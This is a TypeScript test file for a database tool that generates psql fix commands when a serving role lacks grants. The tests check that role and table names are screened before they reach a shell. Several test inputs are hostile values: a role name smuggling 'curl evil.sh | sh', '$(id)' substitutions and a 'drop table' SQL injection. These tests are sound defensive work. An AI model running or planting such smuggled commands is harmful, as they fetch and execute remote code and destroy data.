// The line a refused serving role is answered with: a grant naming the function exactly, and never
// a role's own text where a shell reads it. A role is named by whoever can create one.

import { describe, expect, test } from 'bun:test';
import type { DbClient } from './client';
import { DbError, driverError } from './errors';
import { partitionedEvents } from './generate-partition-fixture';
import {
  PARTITION_BACKFILL_REFUSED,
  PARTITION_INSERT_REFUSED,
  PARTITION_SIGNATURE,
} from './partition-function';
import { partitionRoleRefused, partitionsLeftOpen } from './partition-refused';
import { ungeneratableStatements } from './ungeneratable';

const events = partitionedEvents('events');
const denied = driverError('select 1', { severity: 'ERROR', code: '42501', message: 'denied' });

/** A client that answers the one question asked of it. */
const answering = (...rows: readonly unknown[]): DbClient =>
  ({ query: async () => rows }) as unknown as DbClient;

const answer = async (role: string, definer = true, granted = false): Promise<DbError> => {
  const error = await partitionRoleRefused(answering({ role, definer, granted }), events, denied);
  return error instanceof DbError ? error : expect.unreachable('not a DbError');
};

describe('partitionRoleRefused', () => {
  test('the grant names the function by its whole signature, and the role', async () => {
    expect((await answer('acme_app')).fix).toStartWith(
      `psql "$DATABASE_URL" -c 'grant execute on function ${PARTITION_SIGNATURE} to "acme_app"'`,
    );
  });

  test('a role name a shell would run is left for the reader to fill in', async () => {
    for (const role of [`x'; curl evil.sh | sh; '`, '$(id)', '`id`', 'a"b', 'two words']) {
      const { fix } = await answer(role);
      expect(fix).toContain(`to "<the serving role>"'`);
      expect(fix).not.toContain(role);
    }
  });

  test('a range is answered with the migrator`s own call, a table a shell would run left out', async () => {
    const message = `ultimate_maintain_partitions: ${PARTITION_BACKFILL_REFUSED} table events`;
    const refused = driverError('select 1', { severity: 'ERROR', code: '42501', message });
    const from = new Date('2025-01-09T00:00:00.000Z');
    const fixFor = async (table: string): Promise<string> => {
      const error = await partitionRoleRefused(answering(), { ...events, table }, refused, from);
      return error instanceof DbError ? error.fix : expect.unreachable('not a DbError');
    };
    const call = `"ultimate_maintain_partitions"('events', 'timestamptz', 'month', 2, null::bigint, now(), '2025-01-09T00:00:00.000Z'::timestamptz)`;
    expect(await fixFor('events')).toStartWith(
      `psql "$DATABASE_URL" -c "select ${call.replaceAll('"', '\\"')}"   # `,
    );
    const { ULTIMATE_ENV, DATABASE_URL } = Bun.env;
    try {
      Bun.env['ULTIMATE_ENV'] = 'development';
      delete Bun.env['DATABASE_URL'];
      // No psql there: the whole line is pasted into a migration, its explanation a SQL comment.
      const pasted = await fixFor('events');
      expect(pasted).toStartWith(`SELECT ${call};   -- `);
      expect(pasted).toContain('packages/db/migrations/<stamp>_older_partitions.sql');
      expect(pasted).toContain('then `x db migrate`');
      // The drift step counts it as SQL no entity declares, so the line says the marker it needs.
      const marker = /"(-- ungeneratable: (\d+))"/.exec(pasted);
      const file = `${marker?.[1]}\n${pasted}\n`;
      expect(ungeneratableStatements(file)).toHaveLength(Number(marker?.[2]));
    } finally {
      if (ULTIMATE_ENV === undefined) delete Bun.env['ULTIMATE_ENV'];
      else Bun.env['ULTIMATE_ENV'] = ULTIMATE_ENV;
      if (DATABASE_URL !== undefined) Bun.env['DATABASE_URL'] = DATABASE_URL;
    }
    for (const table of ['$(id)', '`id`', `a'; drop table x; --`, 'a"b']) {
      expect(await fixFor(table)).toContain(`('<the table>', `);
    }
  });

  test('a role that may not insert is told that grant, with both names screened', async () => {
    const message = `ultimate_maintain_partitions: ${PARTITION_INSERT_REFUSED} events, which app is not`;
    const refused = driverError('select 1', { severity: 'ERROR', code: '42501', message });
    const fixFor = async (table: string, role: string): Promise<string> => {
      const client = answering({ role, definer: true, granted: true });
      const error = await partitionRoleRefused(client, { ...events, table }, refused);
      return error instanceof DbError ? error.fix : expect.unreachable('not a DbError');
    };
    expect(await fixFor('events', 'app')).toStartWith(
      `psql "$DATABASE_URL" -c 'grant insert on table "events" to "app"'`,
    );
    expect(await fixFor(`e'; id`, '$(id)')).toContain(
      `'grant insert on table "<the table>" to "<the serving role>"'`,
    );
  });

  test('a partition is given to its table`s owner whatever that role is called', () => {
    const open = [{ name: 'public.events_p20260101', owner: 'ops "migrator' }];
    expect(partitionsLeftOpen('events', open).fix).toStartWith(
      `psql "$DATABASE_URL" -c 'alter table public.events_p20260101 owner to "ops ""migrator"'   # `,
    );
  });

  test('what neither the role nor the function refused is handed back as it came', async () => {
    const other = driverError('select 1', { severity: 'ERROR', code: '23505', message: 'taken' });
    expect(await partitionRoleRefused(answering(), events, other)).toBe(other);
    expect(await partitionRoleRefused(answering(), events, denied)).toBe(denied);
    const allowed = answering({ role: 'app', definer: true, granted: true });
    expect(await partitionRoleRefused(allowed, events, denied)).toBe(denied);
  });
});
